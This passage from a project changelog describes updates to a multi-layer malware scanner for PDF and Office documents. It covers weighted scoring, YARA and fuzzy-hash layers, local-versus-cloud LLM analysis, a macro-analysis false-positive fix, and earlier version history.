  `OPENAI_MODEL`, `FUZZY_SIGNATURE_DB`, `YARA_RULES_DIR` (all env-overridable);
  documented in `.env.example`.
- Smoke-test coverage for the scoring matrix (incl. the technical-over-semantic
  guarantee and the semantic-only clamp) and graceful degradation of the new
  engines.

### Changed

- **Scoring is no longer hardcoded.** The previous
  `severity = 10·db + 5·llm + 5·vt` gave a semantic guess the same weight as
  multi-engine reputation and could not express that a real exec primitive
  matters more than a suspicious sentence. The matrix now guarantees that
  technical evidence outweighs semantic evidence, and that a semantic-only hit
  can never exceed the **Medium** band.
- **Reports are richer.** `generate_report()` now groups flagged files by
  verdict band (most severe first) and lists concrete per-layer evidence plus
  the weighted score breakdown that explains each verdict. The machine-readable
  JSON keeps its previous shape.
- **Startup banner** now shows which detection layers are active and the current
  LLM posture (LOCAL vs CLOUD).
- `analyze_with_chatgpt()` is now a thin alias over the provider-agnostic
  `analyze_with_llm()` (kept for backward compatibility).
- `requirements.txt` documents the new optional dependencies and the Ollama
  setup; all wheels remain x86_64 + ARM64 with no compiler required.

### Fixed

- **Macro analyser false positives on non-Office files.** `olevba`'s parser
  would treat an arbitrary file (a plain `.txt`, or even a `.pdf`) as candidate
  VBA source and report phantom macros. Macro analysis is now gated to real
  Office document extensions, so PDFs and text files no longer show spurious
  "macros present" findings. (The weighted score was already robust to this —
  empty primitive lists contributed nothing — so verdicts are unchanged.)

### Security / privacy

- **OPSEC by default:** potentially sensitive documents are analysed by a local
  model unless you explicitly opt into the cloud.
- Macros are parsed statically and **never executed**.
- YARA output and the scoring breakdown expose rule/indicator names only — never
  raw matched content (privacy + copyright hygiene).
- The prompt-injection hardening of the LLM layer (system/user role separation,
  `temperature = 0`) is preserved across both the local and cloud backends.

### Backward compatibility

- Every result key the GUI reads (`scan_results`, `local_database`,
  `chatgpt_analysis`, `is_malicious`, `md5_hash`, `sha256_hash`,
  `severity_score`, …) is still produced; new keys (`risk_score`, `verdict`,
  `score_breakdown`, and the `fuzzy_hash` / `macro_analysis` / `yara` subkeys)
  are additive.
- A pure local-DB hit still scores exactly `severity_score == 10.0`; a clean
  file `0.0`. The legacy `scan_directory(dir)` / `scan_all_directories()`
  signatures, the progress-callback contract, cancellation, and the JSON+TXT
  report output are unchanged.

## [2.0.0] — earlier

- Cross-platform **desktop GUI** (`gui.py`, CustomTkinter) using the scanner as
  a library, with live progress, per-layer breakdown, report browser, dataset
  import, log stream, and settings.
- **Cross-platform autostart at login** (Windows registry, macOS launchd, Linux
  systemd user service with cron fallback) and optional desktop shortcuts.
- Memory-efficient chunked hashing, streamed-CSV hash database, OCR fallback for
  scanned PDFs, graceful degradation, and prompt-injection hardening of the LLM
  layer. Hardcoded credentials removed in favour of a git-ignored `.env`.

## [1.0.0] — graduation project

- Initial three-layer scanner (local MD5 hash database, VirusTotal reputation,
  OpenAI semantic analysis) for PDF and Word documents, with a single 0–10
  severity score and JSON/TXT reports. B.Sc. graduation project (Grade: B+).
